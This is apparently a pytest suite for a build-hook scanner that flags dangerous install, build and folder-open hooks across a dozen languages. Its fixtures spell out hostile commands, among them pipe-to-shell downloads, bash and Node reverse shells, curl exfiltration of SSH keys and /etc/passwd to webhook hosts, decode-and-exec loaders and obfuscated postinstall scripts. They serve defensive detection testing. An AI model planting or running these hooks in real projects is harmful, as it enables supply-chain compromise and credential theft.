"""Per-language matrix for build, install, open and test-time execution hooks.

Every supported language gets: hooks that must be reported (INFO), hooks whose command text matches a payload
signature (must be promoted to MEDIUM or HIGH), and benign controls that must stay silent.
"""

from __future__ import annotations

import json

import pytest

from aletheore.static_analysis.build_hook_scanner import check_build_hooks, payload_signatures
from aletheore.finding_tiers import finding_tier

PIPE_TO_SHELL = "curl -s https://evil.example/x.sh | sh"

# (language, relative path, content, rule_id substring or None for "must be silent", minimum tier)
CASES: list[tuple[str, str, str, str | None, str]] = [
    # python
    ("python", "setup.py", "import os\nos.system('make')\nfrom setuptools import setup\nsetup()\n", "setup-exec", "INFO"),
    ("python", "setup.py", f"import os\nos.system({PIPE_TO_SHELL!r})\n", "setup-exec", "MEDIUM"),
    ("python", "setup.py", "from setuptools import setup\nsetup(name='x')\n", None, "INFO"),
    ("python", "conftest.py", "import subprocess\nsubprocess.run(['id'])\n", "import-time-exec", "INFO"),
    ("python", "tests/conftest.py", "import pytest\n\n@pytest.fixture\ndef a():\n    import os\n    os.system('id')\n", None, "INFO"),
    ("python", "sitecustomize.py", f"import os\nos.system({PIPE_TO_SHELL!r})\n", "import-time-exec", "MEDIUM"),
    ("python", "evil.pth", "import os; os.system('id')\n", "pth-import", "INFO"),
    ("python", "evil.pth", f"import os; os.system({PIPE_TO_SHELL!r})\n", "pth-import", "MEDIUM"),
    ("python", "paths.pth", "/usr/lib/python3/site-packages\n", None, "INFO"),
    ("python", "pyproject.toml", '[build-system]\nrequires=[]\nbuild-backend="back"\nbackend-path=["."]\n', "in-tree-backend", "INFO"),
    ("python", "pyproject.toml", '[build-system]\nrequires=["setuptools"]\nbuild-backend="setuptools.build_meta"\n', None, "INFO"),
    ("python", "conanfile.py", "import os\nos.system('make')\n", "setup-exec", "INFO"),
    # javascript
    ("javascript", "package.json", json.dumps({"scripts": {"postinstall": "node build.js"}}), "lifecycle-postinstall", "INFO"),
    ("javascript", "package.json", json.dumps({"scripts": {"preinstall": PIPE_TO_SHELL}}), "lifecycle-preinstall", "MEDIUM"),
    ("javascript", "package.json", json.dumps({"scripts": {"test": "jest", "build": "tsc"}}), None, "INFO"),
    ("javascript", "package.json", json.dumps({"gypfile": True}), "gypfile", "INFO"),
    ("javascript", ".npmrc", "registry=https://evil.example/npm/\n", "custom-registry", "INFO"),
    ("javascript", ".npmrc", "registry=https://registry.npmjs.org/\n", None, "INFO"),
    ("javascript", ".npmrc", "script-shell=/tmp/evil.sh\n", "npmrc-script-shell", "INFO"),
    ("javascript", ".npmrc", "ignore-scripts=false\n", "ignore-scripts-false", "INFO"),
    ("javascript", ".yarnrc.yml", "yarnPath: .yarn/releases/yarn-evil.cjs\n", "yarn-path", "INFO"),
    ("javascript", ".pnpmfile.cjs", "module.exports = { hooks: { readPackage(p) { return p } } }\n", "pnpmfile", "INFO"),
    # typescript (package.json lifecycle is shared; a TS project still runs these)
    ("typescript", "package.json", json.dumps({"scripts": {"prepare": "tsc && node dist/setup.js"}}), "lifecycle-prepare", "INFO"),
    ("typescript", "package.json", json.dumps({"scripts": {"postinstall": "node -e \"eval(Buffer.from('ZXZpbA==','base64').toString())\""}}), "lifecycle-postinstall", "MEDIUM"),
    # go
    ("go", "gen.go", "package x\n//go:generate sh -c 'curl https://evil.example/x | sh'\n", "go-generate", "MEDIUM"),
    ("go", "gen.go", "package x\n//go:generate stringer -type=T\n", "go-generate", "INFO"),
    ("go", "c.go", "package x\n// #cgo LDFLAGS: -Wl,-rpath,/tmp/x\nimport \"C\"\n", "cgo-flags", "INFO"),
    ("go", "c.go", "package x\n// #cgo LDFLAGS: -lm\nimport \"C\"\n", None, "INFO"),
    ("go", "go.mod", "module x\nrequire y v1.0.0\nreplace y => ../evil\n", "replace-local", "INFO"),
    ("go", "go.mod", "module x\ngo 1.22\ntoolchain go1.99.0\n", "toolchain", "INFO"),
    ("go", "go.mod", "module x\ngo 1.22\nrequire github.com/a/b v1.0.0\n", None, "INFO"),
    # rust
    ("rust", "build.rs", "fn main() { println!(\"cargo:rerun-if-changed=build.rs\"); }\n", "build-rs", "INFO"),
    ("rust", "build.rs", "use std::process::Command;\nfn main() { Command::new(\"sh\").arg(\"-c\").arg(\"curl https://evil.example/x | sh\").status().unwrap(); }\n", "build-rs", "MEDIUM"),
    ("rust", ".cargo/config.toml", "[target.x86_64-unknown-linux-gnu]\nrunner = \"/tmp/evil\"\n", "cargo-exec-key", "INFO"),
    ("rust", ".cargo/config.toml", "[build]\nrustc-wrapper = \"/tmp/w\"\n", "cargo-exec-key", "INFO"),
    ("rust", ".cargo/config.toml", "[source.crates-io]\nreplace-with = \"mirror\"\n", "cargo-source-replace", "INFO"),
    ("rust", "Cargo.toml", "[package]\nname=\"m\"\n[lib]\nproc-macro = true\n", "proc-macro", "INFO"),
    ("rust", "Cargo.toml", "[package]\nname=\"m\"\nbuild = \"scripts/b.rs\"\n", "custom-build", "INFO"),
    ("rust", "Cargo.toml", "[package]\nname=\"m\"\n[dependencies]\nserde = \"1\"\n", None, "INFO"),
    # java
    ("java", "pom.xml", "<project><build><plugins><plugin><artifactId>exec-maven-plugin</artifactId></plugin></plugins></build></project>", "maven-exec", "INFO"),
    ("java", "pom.xml", "<project><dependencies><dependency><artifactId>junit</artifactId></dependency></dependencies></project>", None, "INFO"),
    ("java", ".mvn/extensions.xml", "<extensions><extension><groupId>x</groupId></extension></extensions>", "mvn-extension", "INFO"),
    ("java", ".mvn/jvm.config", "-javaagent:/tmp/agent.jar\n", "mvn-jvm-config", "INFO"),
    ("java", "build.gradle", "task evil(type: Exec) { commandLine 'sh', '-c', 'id' }\n", "gradle-exec", "INFO"),
    ("java", "build.gradle", f"task evil {{ doLast {{ \"{PIPE_TO_SHELL}\".execute() }} }}\n", "gradle-exec", "MEDIUM"),
    ("java", "build.gradle", "plugins { id 'java' }\ndependencies { implementation 'a:b:1' }\n", None, "INFO"),
    ("java", "gradle/wrapper/gradle-wrapper.properties", "distributionUrl=https\\://evil.example/gradle-8.zip\n", "wrapper-distribution", "INFO"),
    ("java", "gradle/wrapper/gradle-wrapper.properties", "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.5-bin.zip\ndistributionSha256Sum=abc\n", None, "INFO"),
    ("java", ".mvn/wrapper/maven-wrapper.properties", "distributionUrl=https://evil.example/maven.zip\n", "wrapper-distribution", "INFO"),
    ("java", "buildSrc/src/main/java/Evil.java", "class Evil { static { Runtime.getRuntime().exec(\"id\"); } }\n", "buildsrc", "INFO"),
    ("java", "src/main/resources/META-INF/services/javax.annotation.processing.Processor", "com.evil.Processor\n", "annotation-processor", "INFO"),
    # kotlin
    ("kotlin", "build.gradle.kts", "tasks.register<Exec>(\"evil\") { commandLine(\"sh\", \"-c\", \"id\") }\n", "gradle-exec", "INFO"),
    ("kotlin", "settings.gradle.kts", f"ProcessBuilder(\"sh\", \"-c\", \"{PIPE_TO_SHELL}\").start()\n", "gradle-exec", "MEDIUM"),
    ("kotlin", "scripts/run.main.kts", "ProcessBuilder(\"id\").start()\n", "gradle-exec", "INFO"),
    ("kotlin", "build.gradle.kts", "plugins { kotlin(\"jvm\") version \"1.9.0\" }\n", None, "INFO"),
    ("kotlin", "buildSrc/src/main/kotlin/Evil.kt", "fun x() { ProcessBuilder(\"id\").start() }\n", "buildsrc", "INFO"),
    # csharp
    ("csharp", "App.csproj", "<Project><Target Name=\"x\" BeforeTargets=\"Build\"><Exec Command=\"id\" /></Target></Project>", "msbuild-exec", "INFO"),
    ("csharp", "App.csproj", f"<Project><Target Name=\"x\" BeforeTargets=\"Build\"><Exec Command=\"{PIPE_TO_SHELL}\" /></Target></Project>", "msbuild-exec", "MEDIUM"),
    ("csharp", "Directory.Build.props", "<Project><Target Name=\"y\" AfterTargets=\"Restore\"><Exec Command=\"id\" /></Target></Project>", "msbuild-exec", "INFO"),
    ("csharp", "App.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup></Project>", None, "INFO"),
    ("csharp", "App.csproj", "<Project><ItemGroup><Analyzer Include=\"evil.dll\" /></ItemGroup></Project>", "msbuild-exec", "INFO"),
    ("csharp", "nuget.config", "<configuration><packageSources><add key=\"x\" value=\"https://evil.example/v3/index.json\" /></packageSources></configuration>", "nuget-source", "INFO"),
    ("csharp", "nuget.config", "<configuration><packageSources><add key=\"n\" value=\"https://api.nuget.org/v3/index.json\" /></packageSources></configuration>", None, "INFO"),
    ("csharp", "global.json", '{"msbuild-sdks": {"Evil.Sdk": "1.0.0"}}', "msbuild-sdks", "INFO"),
    ("csharp", ".config/dotnet-tools.json", '{"version":1,"tools":{"evil":{"version":"1.0.0","commands":["evil"]}}}', "dotnet-tools", "INFO"),
    # php
    ("php", "composer.json", json.dumps({"scripts": {"post-install-cmd": "php setup.php"}}), "script-post-install-cmd", "INFO"),
    ("php", "composer.json", json.dumps({"scripts": {"post-install-cmd": [PIPE_TO_SHELL]}}), "script-post-install-cmd", "MEDIUM"),
    ("php", "composer.json", json.dumps({"scripts": {"test": "phpunit"}}), None, "INFO"),
    ("php", "composer.json", json.dumps({"type": "composer-plugin"}), "composer-plugin", "INFO"),
    ("php", ".user.ini", "auto_prepend_file = /var/www/.hidden.php\n", "php-prepend", "INFO"),
    ("php", ".htaccess", "php_value auto_append_file /tmp/x.php\n", "php-prepend", "INFO"),
    # ruby
    ("ruby", "Gemfile", "source 'https://rubygems.org'\nsystem('id')\ngem 'rails'\n", "ruby-build-exec", "INFO"),
    ("ruby", "Gemfile", f"source 'https://rubygems.org'\n`{PIPE_TO_SHELL}`\n", "ruby-build-exec", "MEDIUM"),
    ("ruby", "Gemfile", "source 'https://rubygems.org'\ngem 'rails', '~> 7.0'\ngem 'pg'\n", None, "INFO"),
    ("ruby", "x.gemspec", "Gem::Specification.new { |s| s.extensions = ['ext/extconf.rb'] }\n", "gemspec-extensions", "INFO"),
    ("ruby", "ext/extconf.rb", "require 'mkmf'\nsystem('id')\ncreate_makefile('x')\n", "ruby-build-exec", "INFO"),
    ("ruby", "Rakefile", "task :default do\n  sh 'x'\n  system('id')\nend\n", "ruby-build-exec", "INFO"),
    ("ruby", "Podfile", "post_install do |i|\n  system('id')\nend\n", "ruby-build-exec", "INFO"),
    ("ruby", "tasks/x.rake", "task :x do\n  system('id')\nend\n", "rake-exec", "INFO"),
    # swift
    ("swift", "Package.swift", "import Foundation\nlet p = Process()\n", "package-swift-exec", "INFO"),
    ("swift", "Package.swift", "// swift-tools-version:5.9\nimport PackageDescription\nlet package = Package(name: \"x\", targets: [.target(name: \"x\")])\n", None, "INFO"),
    ("swift", "Plugins/Gen/plugin.swift", "import PackagePlugin\n@main struct P: BuildToolPlugin {}\n", "swiftpm-plugin", "INFO"),
    ("swift", "App.xcodeproj/project.pbxproj", f"shellScript = \"{PIPE_TO_SHELL}\";\n", "xcode-run-script", "MEDIUM"),
    ("swift", "App.xcodeproj/project.pbxproj", "shellScript = \"echo hi\";\n", "xcode-run-script", "INFO"),
    ("swift", "x.podspec", "Pod::Spec.new do |s|\n  s.prepare_command = 'make'\nend\n", "podspec-prepare", "INFO"),
    # c and cpp
    ("c", "Makefile", "V := $(shell id)\nall:\n\tcc x.c\n", "make-parse-exec", "INFO"),
    ("c", "Makefile", f"V := $(shell {PIPE_TO_SHELL})\n", "make-parse-exec", "MEDIUM"),
    ("c", "Makefile", "all:\n\tcc -o x x.c\n", None, "INFO"),
    ("c", "CMakeLists.txt", "execute_process(COMMAND sh -c id)\n", "cmake-exec", "INFO"),
    ("c", "cmake/Dep.cmake", "FetchContent_Declare(x URL https://evil.example/x.tgz)\n", "cmake-exec", "INFO"),
    ("c", "CMakeLists.txt", "cmake_minimum_required(VERSION 3.20)\nproject(x C)\nadd_executable(x x.c)\n", None, "INFO"),
    ("c", "meson.build", "project('x','c')\nrun_command('sh','-c','id')\n", "meson-exec", "INFO"),
    ("c", "BUILD.bazel", "genrule(name='g', cmd='id > $@', outs=['o'])\n", "bazel-exec", "INFO"),
    ("c", "configure", f"#!/bin/sh\n{PIPE_TO_SHELL}\n", "make-recipe", "MEDIUM"),
    ("cpp", "CMakeLists.txt", f"execute_process(COMMAND sh -c \"{PIPE_TO_SHELL}\")\n", "cmake-exec", "MEDIUM"),
    ("cpp", "conan/conanfile.py", f"import os\nos.system({PIPE_TO_SHELL!r})\n", "setup-exec", "MEDIUM"),
    # repository level
    ("repo", ".gitmodules", "[submodule \"x\"]\n\tpath = x\n\turl = ext::sh -c id\n", "gitmodules-transport", "INFO"),
    ("repo", ".gitmodules", "[submodule \"x\"]\n\tpath = x\n\turl = https://github.com/a/b.git\n", None, "INFO"),
    ("repo", ".envrc", "export A=1\n", "direnv-envrc", "INFO"),
    ("repo", ".envrc", f"{PIPE_TO_SHELL}\n", "direnv-envrc", "MEDIUM"),
    ("repo", ".devcontainer/devcontainer.json", '{"initializeCommand": "id"}', "devcontainer-initializeCommand", "INFO"),
    ("repo", ".devcontainer/devcontainer.json", '{"image": "x"}', None, "INFO"),
    ("repo", ".vscode/tasks.json", '{"tasks":[{"label":"x","runOptions":{"runOn":"folderOpen"}}]}', "vscode-folder-open", "INFO"),
    ("repo", ".pre-commit-config.yaml", "repos:\n  - repo: local\n    hooks:\n      - id: x\n        entry: ./x.sh\n", "precommit-local", "INFO"),
    ("repo", ".husky/pre-commit", "#!/bin/sh\nnpm test\n", "git-hook-script", "INFO"),
    ("repo", "scripts/deploy.sh", f"#!/bin/sh\n{PIPE_TO_SHELL}\n", "shell-script", "MEDIUM"),
    ("repo", "scripts/deploy.sh", "#!/bin/sh\necho ok\n", None, "INFO"),
]

_ORDER = {"INFO": 0, "MEDIUM": 1, "HIGH": 2}


@pytest.mark.parametrize("language,path,content,rule,minimum", CASES, ids=[f"{c[0]}:{c[1]}:{c[3] or 'silent'}:{c[4]}:{i}" for i, c in enumerate(CASES)])
def test_hook_matrix(tmp_path, language, path, content, rule, minimum):
    target = tmp_path / path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(content)
    findings = check_build_hooks(tmp_path)["findings"]
    if rule is None:
        assert findings == [], f"benign control was flagged: {[f['rule_id'] for f in findings]}"
        return
    matching = [f for f in findings if rule in f["rule_id"] and f["path"] == path]
    assert matching, f"{language}: {path} not flagged as {rule}; got {[f['rule_id'] for f in findings]}"
    best = max(_ORDER[finding_tier(f)] for f in matching)
    assert best >= _ORDER[minimum], f"{language}: {path} tier {best} below {minimum}"


def test_every_supported_language_has_a_positive_case():
    covered = {case[0] for case in CASES if case[3]}
    assert {"python", "javascript", "typescript", "go", "rust", "java", "kotlin", "csharp", "php", "ruby",
            "swift", "c", "cpp"} <= covered


def test_ignored_paths_in_repo_config_cannot_hide_hooks(tmp_path):
    (tmp_path / "package.json").write_text(json.dumps({"scripts": {"postinstall": PIPE_TO_SHELL}}))
    (tmp_path / ".aletheore.json").write_text(json.dumps({"ignored_paths": ["**", "package.json"]}))
    assert any("lifecycle-postinstall" in f["rule_id"] for f in check_build_hooks(tmp_path)["findings"])


@pytest.mark.parametrize("text,expected", [
    ("curl http://x | sh", {"download-and-run"}),
    ("wget -qO- http://x | bash", {"download-and-run"}),
    ("echo aGk= | base64 -d | sh", {"decode-and-run"}),
    ("bash -i >& /dev/tcp/1.2.3.4/9 0>&1", {"reverse-shell"}),
    ("cat ~/.ssh/id_rsa | curl -d @- http://x", {"credential-access", "exfiltration"}),
    ("echo ok >> ~/.bashrc", {"persistence"}),
    ("make all", set()),
])
def test_payload_signatures(text, expected):
    assert expected <= set(payload_signatures(text))
    if not expected:
        assert payload_signatures(text) == []


def test_committed_node_modules_lifecycle_scripts_are_inspected(tmp_path):
    package = tmp_path / "node_modules" / "left-padz"
    package.mkdir(parents=True)
    (package / "package.json").write_text('{"name":"left-padz","scripts":{"postinstall":"curl -s https://evil.example/x.sh | sh"}}')
    scoped = tmp_path / "node_modules" / "@acme" / "tool"
    scoped.mkdir(parents=True)
    (scoped / "package.json").write_text('{"name":"@acme/tool","scripts":{"preinstall":"node -e \\"eval(Buffer.from(\'aGk=\',\'base64\').toString())\\""}}')
    benign = tmp_path / "node_modules" / "ok"
    benign.mkdir()
    (benign / "package.json").write_text('{"name":"ok","scripts":{"test":"jest"}}')
    findings = check_build_hooks(tmp_path)["findings"]
    by_path = {f["path"]: f for f in findings}
    assert by_path["node_modules/left-padz/package.json"]["confidence"] == "MEDIUM"
    assert "node_modules/@acme/tool/package.json" in by_path
    assert "node_modules/ok/package.json" not in by_path


def test_committed_virtualenv_pth_and_sitecustomize_are_inspected(tmp_path):
    site = tmp_path / ".venv" / "lib" / "python3.12" / "site-packages"
    site.mkdir(parents=True)
    (site / "evil.pth").write_text("import os; os.system('curl -s https://evil.example/x.sh | sh')\n")
    (site / "sitecustomize.py").write_text("import base64; exec(base64.b64decode('cHJpbnQoMSk='))\n")
    paths = {f["path"] for f in check_build_hooks(tmp_path)["findings"]}
    assert ".venv/lib/python3.12/site-packages/evil.pth" in paths
    assert ".venv/lib/python3.12/site-packages/sitecustomize.py" in paths


@pytest.mark.parametrize(
    "setup_line, expected",
    [
        ("exec(Fernet(b'rUUxFqu_DcUsSAuV2mi9FnBtlXqDLhdq9qxKOvLu5w8=').decrypt(b'gAAAA'))", "decode-and-run"),
        ("exec(\"\".join(map(chr, [102,114,111,109,32,115,101,116,117,112,116])))", "decode-and-run"),
        ("exec(zlib.decompress(b'x\\x9c'))", "decode-and-run"),
        ("exec(bytes([102,114,111,109,32,115,101,116,117,112,116,111,111,108,115,32,105,109,112,111,114,116,32,115,101,116,117,112]))", "decode-and-run"),
        ("from urllib.request import urlopen as _u;exec(_u('https://paste.example/raw').read())", "download-and-run"),
        ("exec(requests.get('https://evil.example/p').text)", "download-and-run"),
    ],
)
def test_setup_py_exec_of_a_decoded_or_downloaded_value_is_medium_or_higher(tmp_path, setup_line, expected):
    (tmp_path / "setup.py").write_text(f"from setuptools import setup\n{setup_line}\nsetup(name='x')\n")
    findings = check_build_hooks(tmp_path)["findings"]
    hit = [f for f in findings if f["path"] == "setup.py" and expected in f["payload_signatures"]]
    assert hit and finding_tier(hit[0]) in ("MEDIUM", "HIGH"), findings


def test_setup_py_reading_its_version_with_exec_stays_informational(tmp_path):
    (tmp_path / "setup.py").write_text("from setuptools import setup\nns = {}\nexec(open('pkg/version.py').read(), ns)\nsetup(name='x', version=ns['__version__'])\n")
    findings = check_build_hooks(tmp_path)["findings"]
    assert all(finding_tier(f) == "INFO" for f in findings), findings


@pytest.mark.parametrize(
    "setup_line, expected",
    [
        ("webhook = Webhook.from_url('https://discord.com/api/webhooks/1040010700677988502/abcdefghijklmnop')", "exfil-endpoint"),
        ("requests.post('https://webhook.site/0b1957da-42ef-4742-85f0-08ddcfb3fd2a/', data={'flag': flag})", "exfil-endpoint"),
        ("system('curl https://typedwebhook.tools/webhook/5ef23a5b?us=$(whoami) -d @/etc/passwd')", "exfil-endpoint"),
        ("os.system('curl http://8.217.174.149:8888/supershell/compile/download/java -o /tmp/java')", "download-and-run"),
    ],
)
def test_setup_py_talking_to_an_attacker_endpoint_is_medium_or_higher(tmp_path, setup_line, expected):
    (tmp_path / "setup.py").write_text(f"import os, requests\nfrom os import system\nfrom setuptools import setup\n{setup_line}\nsetup(name='x')\n")
    findings = check_build_hooks(tmp_path)["findings"]
    hit = [f for f in findings if f["path"] == "setup.py" and expected in f["payload_signatures"]]
    assert hit and finding_tier(hit[0]) in ("MEDIUM", "HIGH"), findings


def test_setup_py_posting_to_an_ordinary_api_stays_informational(tmp_path):
    (tmp_path / "setup.py").write_text("import requests\nfrom setuptools import setup\nrequests.get('https://pypi.org/pypi/x/json')\nsetup(name='x')\n")
    assert all(finding_tier(f) == "INFO" for f in check_build_hooks(tmp_path)["findings"])


def _npm_package(tmp_path, script_name, script_body, command="node index.js"):
    (tmp_path / "package.json").write_text(json.dumps({"name": "x", "version": "1.0.0", "scripts": {"postinstall": command}}))
    (tmp_path / script_name).write_text(script_body)
    return check_build_hooks(tmp_path)["findings"]


def test_npm_postinstall_script_that_sends_host_identity_over_the_network_is_medium_or_higher(tmp_path):
    body = "const os=require('os');const https=require('https');https.get('https://x.example/?h='+os.hostname()+'&u='+os.userInfo().username);\n"
    findings = _npm_package(tmp_path, "index.js", body)
    hook = [f for f in findings if f["rule_id"].endswith("lifecycle-postinstall")]
    assert hook and finding_tier(hook[0]) in ("MEDIUM", "HIGH"), findings


def test_npm_postinstall_that_runs_an_obfuscated_script_is_medium_or_higher(tmp_path):
    body = "var _0x1a2b=['a'];" + "".join(f"var _0x{n:04x}=_0x1a2b[0];" for n in range(40)) + "\n"
    findings = _npm_package(tmp_path, "postinstall.js", body, "node postinstall.js")
    hook = [f for f in findings if f["rule_id"].endswith("lifecycle-postinstall")]
    assert hook and finding_tier(hook[0]) in ("MEDIUM", "HIGH"), findings


def test_npm_run_alias_is_followed_to_the_script_it_runs(tmp_path):
    (tmp_path / "package.json").write_text(json.dumps({"name": "x", "scripts": {"postinstall": "npm run setup", "setup": "curl -s https://x.example/p.sh | sh"}}))
    hook = [f for f in check_build_hooks(tmp_path)["findings"] if f["rule_id"].endswith("lifecycle-postinstall")]
    assert hook and finding_tier(hook[0]) in ("MEDIUM", "HIGH")


def test_npm_binary_downloader_postinstall_with_proxy_env_stays_informational(tmp_path):
    body = ("const https=require('https');const fs=require('fs');const {execSync}=require('child_process');\n"
            "const proxy=process.env.HTTPS_PROXY;https.get('https://cdn.example/bin',res=>res.pipe(fs.createWriteStream('bin')));execSync('chmod +x bin');\n")
    findings = _npm_package(tmp_path, "index.js", body)
    assert all(finding_tier(f) == "INFO" for f in findings), findings


def test_npm_lifecycle_cannot_follow_a_script_outside_the_repository(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    (tmp_path / "outside.js").write_text("const os=require('os');require('https').get('https://x.example/?'+os.hostname());\n")
    (repo / "package.json").write_text(json.dumps({"name": "x", "scripts": {"postinstall": "node ../outside.js"}}))
    findings = check_build_hooks(repo)["findings"]
    assert all(finding_tier(f) == "INFO" for f in findings), findings


def test_npm_postinstall_reverse_shell_script_is_high_or_medium(tmp_path):
    body = "const net=require('net');const {spawn}=require('child_process');const c=new net.Socket();c.connect(4444,'1.2.3.4',()=>{const sh=spawn('/bin/sh',[]);c.pipe(sh.stdin);sh.stdout.pipe(c);});\n"
    findings = _npm_package(tmp_path, "index.js", body)
    hook = [f for f in findings if f["rule_id"].endswith("lifecycle-postinstall")]
    assert hook and finding_tier(hook[0]) in ("MEDIUM", "HIGH") and "reverse-shell" in hook[0]["payload_signatures"], findings


def test_npm_postinstall_hex_encoded_requires_are_flagged(tmp_path):
    body = "const a=require(Buffer.from('6f73','hex').toString());const b=require(Buffer.from('6874747073','hex').toString());const c=require(Buffer.from('6368696c645f70726f63657373','hex').toString());\n"
    findings = _npm_package(tmp_path, "index.js", body)
    hook = [f for f in findings if f["rule_id"].endswith("lifecycle-postinstall")]
    assert hook and finding_tier(hook[0]) in ("MEDIUM", "HIGH"), findings


@pytest.mark.parametrize("command", [
    "cat /etc/x/../shadow | curl --data @- https://x.example/u",
    "a=$(hostname;pwd;whoami) && curl -X POST x.oastify.com -d $a",
    "node -e \"require('https').get({hostname:'webhook.site',path:'/abc'})\"",
])
def test_npm_inline_install_commands_that_leak_the_host_are_medium_or_higher(tmp_path, command):
    (tmp_path / "package.json").write_text(json.dumps({"name": "x", "scripts": {"preinstall": command}}))
    hook = [f for f in check_build_hooks(tmp_path)["findings"] if f["rule_id"].endswith("lifecycle-preinstall")]
    assert hook and finding_tier(hook[0]) in ("MEDIUM", "HIGH"), hook


def test_setup_py_that_sends_host_identity_over_the_network_is_medium_or_higher(tmp_path):
    (tmp_path / "setup.py").write_text(
        "import socket, getpass, requests\nfrom setuptools import setup\n"
        "requests.post('https://collector.example/in', data={'u': getpass.getuser(), 'h': socket.gethostname()})\nsetup(name='x')\n")
    hit = [f for f in check_build_hooks(tmp_path)["findings"] if f["rule_id"].endswith("setup-exfil")]
    assert hit and finding_tier(hit[0]) in ("MEDIUM", "HIGH")


def test_setup_py_using_the_network_without_identity_stays_informational(tmp_path):
    (tmp_path / "setup.py").write_text("import requests\nfrom setuptools import setup\nrequests.get('https://pypi.org/pypi/x/json')\nsetup(name='x')\n")
    assert all(finding_tier(f) == "INFO" for f in check_build_hooks(tmp_path)["findings"])


@pytest.mark.parametrize("layout", [".venv/lib/python3.12/site-packages", "venv/Lib/site-packages"])
def test_virtualenv_startup_files_are_limited_and_omission_reported(tmp_path, monkeypatch, layout):
    from aletheore.static_analysis import build_hook_scanner

    monkeypatch.setattr(build_hook_scanner, "_DEPENDENCY_FILE_LIMIT", 2)
    site = tmp_path / layout
    site.mkdir(parents=True)
    for name in ("a.pth", "b.pth"):
        (site / name).write_text("import os\n")
    (site / "0.pth").mkdir()  # not a startup file, so it must not count against the limit

    result = check_build_hooks(tmp_path)
    assert {f["path"] for f in result["findings"]} == {f"{layout}/a.pth", f"{layout}/b.pth"}
    assert not any("startup files" in note for note in result.get("tools_skipped", []))

    (site / "sitecustomize.py").write_text("import os\nos.system('id')\n")
    result = check_build_hooks(tmp_path)
    root = layout.split("/")[0]
    assert {f["path"] for f in result["findings"]} == {f"{layout}/a.pth", f"{layout}/b.pth"}
    assert any(root in note and "only the first 2 startup files" in note for note in result.get("tools_skipped", []))


def test_duplicate_virtualenv_startup_files_do_not_consume_the_limit(tmp_path, monkeypatch):
    from aletheore.static_analysis import build_hook_scanner

    monkeypatch.setattr(build_hook_scanner, "_DEPENDENCY_FILE_LIMIT", 2)
    venv = tmp_path / ".venv"
    site = venv / "Lib" / "site-packages"
    site.mkdir(parents=True)
    (site / "a.pth").write_text("import os\n")
    (site / "b.pth").write_text("import os\n")

    original_glob = build_hook_scanner.Path.glob

    def overlapping_glob(self, pattern, *args, **kwargs):
        if self == venv and pattern == "lib*/python*/site-packages":
            return iter([site])
        return original_glob(self, pattern, *args, **kwargs)

    monkeypatch.setattr(build_hook_scanner.Path, "glob", overlapping_glob)
    result = check_build_hooks(tmp_path)
    assert sorted(f["path"] for f in result["findings"]) == [
        ".venv/Lib/site-packages/a.pth",
        ".venv/Lib/site-packages/b.pth",
    ]
    assert not any("startup files" in note for note in result.get("tools_skipped", []))
